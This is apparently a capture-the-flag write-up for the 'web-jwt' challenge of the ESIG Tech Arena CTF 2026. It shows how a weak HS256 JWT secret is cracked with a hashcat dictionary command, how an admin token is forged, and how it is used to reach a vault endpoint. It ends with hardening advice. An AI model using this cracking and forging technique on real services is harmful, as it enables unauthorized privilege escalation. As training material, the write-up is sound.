---
title: "ESIG Tech Arena CTF 2026: web-jwt"
description: "Cracking a weak HS256 secret with hashcat, then forging an admin token."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | ESIG Tech Arena CTF 2026 |
| **Category** | Web |
| **Team** | Chibrax2000 |
| **Target** | `https://chal-21-web-jwt.ctf.esig.tg` |
| **Flag** | `ESIGctf{jwT_w34k_s3cr3t}` |
| **Solved By** | **Dooom** |

---

**Context:** the Agency's VIP portal. An `invite` token is provided; access to the vault (`/vault`) is reserved for the admin role.

---

## 1. Reconnaissance

The home page spells out the procedure:

![The home page instructions](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_9.png)
{: .shadow .rounded-10 }

```
Obtenez votre jeton : /login?user=invite
Puis accédez à /vault?token=<jwt>. Réservé au rôle admin.
```

Request on `/login?user=invite`:

![The guest token and the hint](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_10.png)
{: .shadow .rounded-10 }

```json
{
  "hint": "le secret de signature est un mot de passe tres courant (top rockyou)",
  "token": "eyJhbGciOiAiSFMyNTYiLCAidHlwIjogIkpXVCJ9.eyJ1c2VyIjogImludml0ZSIsICJyb2xlIjogImd1ZXN0IiwgImlhdCI6IDE3ODk2NDk5NjR9.gs8Zpht_ZNdweP28wvosg-VulToevcVn8ej2zbZi2qI"
}
```

The `hint` field is explicit: the HMAC secret used to sign the JWT (`alg: HS256`) is a common password, present in the **rockyou.txt** wordlist.

Decoding the token (header and payload):

```json
// Header
{ "alg": "HS256", "typ": "JWT" }

// Payload
{ "user": "invite", "role": "guest", "iat": 1789649964 }
```

-> Role `guest`. To reach the vault, we need a token with `role: admin`, but signed correctly with the same secret.

## 2. Cracking the HMAC secret

With the token in HS256, a direct dictionary attack is possible via **hashcat** (mode `16500`, JWT):

![Running hashcat against the JWT](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_11.png)
{: .shadow .rounded-10 }

```bash
export token=eyJhbGciOiAiSFMyNTYiLCAidHlwIjogIkpXVCJ9.eyJ1c2VyIjogImludml0ZSIsICJyb2xlIjogImd1ZXN0IiwgImlhdCI6IDE3ODk2NDk5NjR9.gs8Zpht_ZNdweP28wvosg-VulToevcVn8ej2zbZi2qI

hashcat -a 0 -m 16500 $token /usr/share/wordlists/rockyou.txt
```

**Result:**

```
Status..........: Cracked
...eyJ1c2VyIjogImludml0ZSIsICJyb2xlIjogImd1ZXN0IiwgImlhdCI6IDE3ODk2NDk5NjR9.gs8Zpht_...:sunshine
```

-> HMAC secret found: **`sunshine`**.

![Signature verified with the cracked secret](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_12.png)
{: .shadow .rounded-10 }

Verification on a JWT debugger (e.g. jwt.io): token pasted, secret `sunshine` entered -> **"Signature Verified"** confirmed.

## 3. Forging the admin token

With the secret known, we can modify the payload and **legitimately re-sign** the token (unlike an algorithm-confusion attack, here we cracked the real secret directly).

Modifying the payload:

![Editing the payload role to admin](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_13.png)
{: .shadow .rounded-10 }

![The re-signed admin token](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_14.png)
{: .shadow .rounded-10 }

```json
{
  "user": "invite",
  "role": "admin",
  "iat": 1789649964
}
```

Signing with the `sunshine` secret (via a JWT encoder):

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiaW52aXRlIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzg5NjQ5OTY0fQ.PjaGoGAU3Tq2BCX3mQinoD4won-LtJqwYR3c6LUv7Zw
```

## 4. Accessing the vault

```
GET /vault?token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiaW52aXRlIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzg5NjQ5OTY0fQ.PjaGoGAU3Tq2BCX3mQinoD4won-LtJqwYR3c6LUv7Zw
```

**Response:**

![The vault response containing the flag](/assets/img/posts/esig-tech-arena-2026/esig-web-jwt/image_15.png)
{: .shadow .rounded-10 }

```json
{
  "message": "Bienvenue, invite",
  "flag": "ESIGctf{jwT_w34k_s3cr3t}"
}
```

## 5. Key takeaways

- **HS256 depends entirely on the strength of the secret**: unlike RS256 (an asymmetric key pair), a weak or common HMAC secret is crackable offline by dictionary, with no interaction with the server.
- **hashcat mode 16500** is made exactly for this case: cracking the signing secret of an HS256/HS384/HS512 JWT.
- Once the secret is found, there is no need to exploit an algorithm confusion: we can *legitimately* sign any payload, including raising our own privileges (`role: guest` -> `role: admin`).
- **Hardening recommendation**: use a long, random HMAC secret (at least 256 bits, generated cryptographically), or prefer RS256/ES256 with key rotation to avoid this kind of offline dictionary attack.

## 6. Flag

```
ESIGctf{jwT_w34k_s3cr3t}
```

---

*Challenge solved by **Dooom***
